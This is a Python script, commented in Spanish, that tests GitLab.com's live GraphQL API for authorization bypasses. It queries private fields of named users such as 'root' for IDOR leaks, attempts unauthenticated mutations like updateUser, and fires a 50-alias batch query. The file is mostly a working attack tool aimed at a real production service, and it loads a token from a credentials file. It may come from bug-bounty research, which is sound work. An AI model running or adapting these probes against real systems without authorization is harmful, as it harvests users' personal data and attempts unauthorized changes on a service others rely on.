"""
🔴 PARED #1: GraphQL Authorization Bypass Tester
Test si los 301 campos "sensibles" están realmente protegidos
"""
import requests
import json
import time

class GraphQLAuthzTester:
    def __init__(self, token=None):
        self.url = 'https://gitlab.com/api/graphql'
        self.headers = {}
        if token:
            self.headers['Authorization'] = f'Bearer {token}'
        self.findings = []
    
    def test_field_without_auth(self, field_path, object_type="User"):
        """Test si un campo es accesible sin autenticación"""
        
        # Query sin auth
        query = f"""
        query TestUnauth {{
            users(first: 1) {{
                nodes {{
                    {field_path}
                }}
            }}
        }}
        """
        
        try:
            # Request SIN token
            r = requests.post(
                self.url,
                json={'query': query},
                timeout=10
            )
            
            if r.status_code == 200:
                data = r.json()
                
                # Check si hay errores
                if 'errors' in data:
                    return {'status': 'protected', 'error': data['errors'][0].get('message')}
                
                # Check si devolvió datos
                if 'data' in data and data['data'].get('users'):
                    nodes = data['data']['users'].get('nodes', [])
                    if nodes and nodes[0]:
                        return {
                            'status': 'VULNERABLE',
                            'data': nodes[0],
                            'severity': 'HIGH'
                        }
                
                return {'status': 'empty'}
            else:
                return {'status': 'error', 'code': r.status_code}
                
        except Exception as e:
            return {'status': 'exception', 'error': str(e)}
    
    def test_idor_via_graphql(self, victim_username="gitlab-bot"):
        """Test IDOR: acceder a datos privados de otro usuario"""
        
        sensitive_fields = [
            'email',
            'publicEmail', 
            'location',
            'webUrl',
            'state',
            'status',
            'groupMemberships { nodes { group { name } } }',
            'authoredMergeRequests { count }',
            'assignedMergeRequests { count }'
        ]
        
        print(f"\n🎯 Testing IDOR for user: {victim_username}")
        print("="*60)
        
        for field in sensitive_fields:
            query = f"""
            query IDORTest {{
                user(username: "{victim_username}") {{
                    username
                    {field}
                }}
            }}
            """
            
            try:
                r = requests.post(
                    self.url,
                    json={'query': query},
                    headers=self.headers,
                    timeout=10
                )
                
                if r.status_code == 200:
                    data = r.json()
                    
                    if 'errors' in data:
                        print(f"   🔒 {field}: Protected")
                    elif 'data' in data and data['data'].get('user'):
                        user_data = data['data']['user']
                        field_value = user_data.get(field.split()[0])
                        
                        if field_value:
                            print(f"   🚨 {field}: LEAKED → {field_value}")
                            
                            self.findings.append({
                                'type': 'IDOR via GraphQL',
                                'field': field,
                                'victim': victim_username,
                                'data': field_value,
                                'severity': 'MEDIUM' if 'email' in field else 'LOW'
                            })
                        else:
                            print(f"   ℹ️  {field}: Null/Empty")
                    else:
                        print(f"   ⚠️  {field}: No data")
                
                time.sleep(0.3)  # Rate limiting
                
            except Exception as e:
                print(f"   ❌ {field}: Error - {e}")
    
    def test_mutation_without_auth(self):
        """Test si mutations críticas son accesibles sin auth"""
        
        dangerous_mutations = [
            ('createNote', 'Create note on any project'),
            ('addProjectToSecurityDashboard', 'Add to security dashboard'),
            ('updateUser', 'Update user profile'),
            ('createSnippet', 'Create snippet'),
        ]
        
        print("\n🎯 Testing Mutations Without Auth")
        print("="*60)
        
        for mutation_name, description in dangerous_mutations:
            query = f"""
            mutation Test {{
                {mutation_name}(input: {{}}) {{
                    errors
                }}
            }}
            """
            
            try:
                # Sin token
                r = requests.post(
                    self.url,
                    json={'query': query},
                    timeout=10
                )
                
                if r.status_code == 200:
                    data = r.json()
                    
                    if 'errors' in data:
                        error_msg = data['errors'][0].get('message', '')
                        
                        if 'not authorized' in error_msg.lower() or 'authentication' in error_msg.lower():
                            print(f"   🔒 {mutation_name}: Protected")
                        else:
                            print(f"   ⚠️  {mutation_name}: {error_msg}")
                    else:
                        print(f"   🚨 {mutation_name}: EXECUTED!")
                        self.findings.append({
                            'type': 'Unauthorized Mutation',
                            'mutation': mutation_name,
                            'severity': 'CRITICAL'
                        })
                
                time.sleep(0.3)
                
            except Exception as e:
                print(f"   ❌ {mutation_name}: {e}")
    
    def test_batch_queries(self):
        """Test si podemos hacer queries en batch sin limit"""
        
        print("\n🎯 Testing Batch Query Limits")
        print("="*60)
        
        # Crear 50 queries en paralelo
        batch_query = "query BatchTest {\n"
        
        for i in range(50):
            batch_query += f'''
            user{i}: user(username: "gitlab-bot") {{
                username
                publicEmail
            }}
            '''
        
        batch_query += "\n}"
        
        try:
            r = requests.post(
                self.url,
                json={'query': batch_query},
                timeout=15
            )
            
            if r.status_code == 200:
                data = r.json()
                
                if 'errors' in data:
                    print(f"   🔒 Batch blocked: {data['errors'][0].get('message')}")
                else:
                    print(f"   🚨 50 queries executed in single request!")
                    self.findings.append({
                        'type': 'Batch Query Abuse',
                        'severity': 'MEDIUM',
                        'details': '50 parallel queries allowed'
                    })
            
        except requests.Timeout:
            print("   ⚠️  Request timeout (possible DoS vector)")
        except Exception as e:
            print(f"   ❌ Error: {e}")
    
    def generate_report(self):
        """Generar reporte de findings"""
        
        report = {
            'test_type': 'GraphQL Authorization',
            'total_findings': len(self.findings),
            'findings': self.findings
        }
        
        with open('GitLabHunt/graphql_authz_report.json', 'w') as f:
            json.dump(report, f, indent=2)
        
        return report


def main():
    print("="*70)
    print("🔴 GRAPHQL AUTHORIZATION BYPASS TESTER")
    print("="*70)
    print("Testing: Field-level permissions, IDOR, Mutations")
    print("="*70)
    
    # Configurar token si existe
    try:
        with open('GitLabHunt/credentials.txt') as f:
            lines = f.readlines()
            token = [l.split('=')[1].strip() for l in lines if l.startswith('TOKEN')][0]
    except:
        token = None
        print("\n⚠️  No token found - testing without auth only\n")
    
    tester = GraphQLAuthzTester(token)
    
    # TESTS
    tester.test_idor_via_graphql("gitlab-bot")
    tester.test_idor_via_graphql("root")  # admin user
    tester.test_mutation_without_auth()
    tester.test_batch_queries()
    
    # Reporte
    print("\n" + "="*70)
    print("📊 AUTHORIZATION TESTING REPORT")
    print("="*70)
    
    report = tester.generate_report()
    
    if report['total_findings'] > 0:
        print(f"\n🚨 VULNERABILITIES FOUND: {report['total_findings']}\n")
        
        for finding in report['findings']:
            print(f"   [{finding['severity']}] {finding['type']}")
            if 'field' in finding:
                print(f"      Field: {finding['field']}")
            if 'data' in finding:
                print(f"      Data: {finding['data']}")
            print()
    else:
        print("\n✅ No authorization bypasses found")
        print("   (or no vulnerabilities in tested fields)\n")
    
    print(f"💾 Report saved: GitLabHunt/graphql_authz_report.json\n")


if __name__ == "__main__":
    main()
